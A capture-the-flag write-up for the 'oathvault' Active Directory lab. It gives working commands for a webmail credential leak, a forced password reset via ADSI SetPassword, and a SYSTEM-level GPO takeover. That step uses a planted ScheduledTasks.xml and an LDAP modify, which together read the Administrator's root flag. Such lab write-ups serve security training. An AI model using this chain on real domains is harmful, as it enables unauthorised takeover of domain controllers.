![cover](images/oathvault/cover.jpg)

## Overview

oathvault is a medium Windows machine, 50 points, both flags. A small domain with a webmail server on port 10000 and a domain controller behind it. The chain is a credential leak from an inbox, a delegated password reset, and a full GPO takeover through SYSVOL. This is the cleanest active directory attack path in the competition.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.112.28
PORT     STATE SERVICE
53/tcp   open  domain
80/tcp   open  http
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
389/tcp  open  ldap
445/tcp  open  microsoft-ds
5985/tcp open  wsman
10000/tcp open snet-sensor-mgmt
$ nxc smb 10.10.112.28
SMB 10.10.112.28 445 OATHVAULT-DC [*] Windows Server 2022 Build 20348 (name:OATHVAULT-DC) (domain:oathvault.ulfr)
$ curl -s http://10.10.112.28:10000/ | grep -o "<title>[^<]*"
<title>Oathvault Mail</title>
```

Port 10000 runs Usermin webmail for the domain, and the DC sits behind the rest of the port set.

## Foothold: webmail and the first account

The administrator account on the webmail box has a guessable password for the lab, admin / Oathvault, and the inbox there contains the handover mail every admin writes before going on leave. It leaks the support account:

```bash
mira.owusu / Mira-Cache-2026!
```

![the handover mail leaking the support account credentials](images/oathvault/oathvault_webmail_inbox.png)

That account is in Remote Management Users, so WinRM works with it, and the handover share exposes the user flag:

```bash
$ nxc winrm 10.10.112.28 -u mira.owusu -p 'Mira-Cache-2026!'
WINRM 10.10.112.28 5985 DC01 [+] oathvault.ulfr\mira.owusu (Pwn3d!)
$ smbclient //10.10.112.28/handover -U mira.owusu -c 'ls; get user.txt'
user.txt    A   30  Mon Dec 14 04:11:01 2026
nestcon{user_4f1a8251849618ab}
```

## Enumeration: BloodHound and the delegated edge

BloodHound from mira shows a single useful edge: mira is in Helpdesk, and Helpdesk holds User-Force-Change-Password on svc_policy. svc_policy sits in Policy-Operators, and Policy-Operators has GenericWrite on the GPO linked to the Domain Controllers OU:

```bash
$ nxc winrm 10.10.112.28 -u mira.owusu -p 'Mira-Cache-2026!' -X \
  "(New-Object DirectoryServices.DirectorySearcher('(sAMAccountName=svc_policy)')).FindOne() \
   .GetDirectoryEntry().Invoke('SetPassword','SvcPol-Wulf#2026!')"
$ nxc smb 10.10.112.28 -u svc_policy -p 'SvcPol-Wulf#2026!'
SMB 10.10.112.28 445 DC01 [+] oathvault.ulfr\svc_policy:SvcPol-Wulf#2026!
```

No interaction with the victim is needed, an ADSI DirectorySearcher lookup plus SetPassword does it directly.

## Privilege escalation: GPO takeover

Editing a GPO through SYSVOL plus LDAP is the whole attack. The planted ScheduledTasks.xml registers an ImmediateTaskV2 that runs as SYSTEM:

```bash
<?xml version="1.0" encoding="utf-16"?>
<ScheduledTasks clsid="{CC63F200-7309-4ba0-B154-A71CD118DBCC}">
<ImmediateTaskV2 clsid="{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}" name="svcpol" image="0"
  changed="2026-12-13 00:00:00" uid="{11111111-2222-3333-4444-555555555555}"
  userContext="0" removePolicy="0">
<Properties action="C" name="svcpol" runAs="NT AUTHORITY\SYSTEM" logonType="S4U">
<Task version="1.3">
<RegistrationInfo><Author>NT AUTHORITY\SYSTEM</Author>
<Description>x</Description></RegistrationInfo>
<Principals><Principal id="Author">
<UserId>NT AUTHORITY\SYSTEM</UserId>
<RunLevel>HighestAvailable</RunLevel><LogonType>S4U</LogonType>
</Principal></Principals>
<Settings>
<MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
<AllowHardTerminate>true</AllowHardTerminate>
<StartWhenAvailable>true</StartWhenAvailable>
<RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
<AllowStartOnDemand>true</AllowStartOnDemand>
<Enabled>true</Enabled><Hidden>false</Hidden>
<RunOnlyIfIdle>false</RunOnlyIfIdle><WakeToRun>false</WakeToRun>
<ExecutionTimeLimit>PT72H</ExecutionTimeLimit><Priority>7</Priority>
</Settings>
<Actions Context="Author"><Exec><Command>cmd.exe</Command>
<Arguments>/c whoami &gt; \\oathvault.ulfr\SYSVOL\oathvault.ulfr\Policies\
{15ACD939-B1FA-4223-9284-EC95A8932E44}\Machine\out_flag1.txt 2&gt;&amp;1 &amp;
type C:\Users\Administrator\Desktop\root.txt &gt;&gt; \\oathvault.ulfr\SYSVOL\oathvault.ulfr\Policies\
{15ACD939-B1FA-4223-9284-EC95A8932E44}\Machine\out_flag1.txt 2&gt;&amp;1</Arguments>
</Exec></Actions>
<Triggers><TimeTrigger>
<StartBoundary>%LocalTimeXmlEx%</StartBoundary>
<EndBoundary>%LocalTimeXmlEx%</EndBoundary>
<Enabled>true</Enabled></TimeTrigger></Triggers>
</Task>
</Properties></ImmediateTaskV2>
</ScheduledTasks>
```

The supporting files: a minimal GPT.INI at the GPO root, and the LDAP modify that bumps the GPO version and registers the Scheduled Tasks client side extension:

```bash
[General]
Version=131082
```

```bash
dn: CN={15ACD939-B1FA-4223-9284-EC95A8932E44},CN=Policies,CN=System,DC=oathvault,DC=ulfr
changetype: modify
replace: versionNumber
versionNumber: 131082
-
replace: gPCMachineExtensionNames
gPCMachineExtensionNames:: W3tBQURDRUQ2NC03NDZDLTQ2MzMtQTk3Qy1ENjEzNDkwNDY1Mjd9e0NBQjU0NTUyLURFRUEtNDY5MS04MTdFLUVENEE0RDFBRkM3Mn1d
```

The base64 decodes to the canonical extension pair, Scheduled Tasks CSE first:

```bash
[{AADCED64-746C-4633-A97C-D61349046527}{CAB54552-DEEA-4691-817E-ED4A4D1AFC72}]
```

Plant the XML in the GPO's Machine\Preferences\ScheduledTasks directory, drop the GPT.INI at the GPO root, apply the LDAP modify, then force the refresh as mira:

```bash
$ smbclient //10.10.112.28/SYSVOL -U svc_policy \
  -c 'cd oathvault.ulfr\Policies\{15ACD939-...}\Machine; mkdir Preferences; cd Preferences; mkdir ScheduledTasks; cd ScheduledTasks; put ScheduledTasks.xml'
$ smbclient //10.10.112.28/SYSVOL -U svc_policy \
  -c 'cd oathvault.ulfr\Policies\{15ACD939-...}; put GPT.INI'
$ ldapmodify -x -H ldap://10.10.112.28 -D svc_policy@oathvault.ulfr -w '...' -f mod.ldif
modifying entry "CN={15ACD939-...},CN=Policies,CN=System,DC=oathvault,DC=ulfr"
$ nxc winrm 10.10.112.28 -u mira.owusu -X 'gpupdate /force'
```

The task fires as SYSTEM on the DC and writes its output back into SYSVOL, which everyone can read:

```bash
$ smbclient //10.10.112.28/SYSVOL -U svc_policy -c 'cd ...\Machine; get out_flag1.txt'
nestcon{Root_f75eb6a5c4851355}
```

![the full GPO chain: password reset, SYSVOL plant, gpupdate, SYSTEM output](images/oathvault/oathvault_terminal.png)

## Flags and the three details that mattered

```bash
user  nestcon{user_4f1a8251849618ab}
root  nestcon{Root_f75eb6a5c4851355}
```

Three details made this reliable: use an ImmediateTaskV2 with the {9756B581-76EC-4169-9AFC-0CA8D43ADB5F} clsid for the task element, keep %LocalTimeXmlEx% in the trigger boundaries so the CSE resolves the task to now, and bump GPT.INI version and the LDAP versionNumber together, or the DC decides nothing changed and skips your edit. The XML file itself must be UTF-16 with the matching declaration, and on a fresh spawn the svc_policy password reset is the first step, its original password does not work.
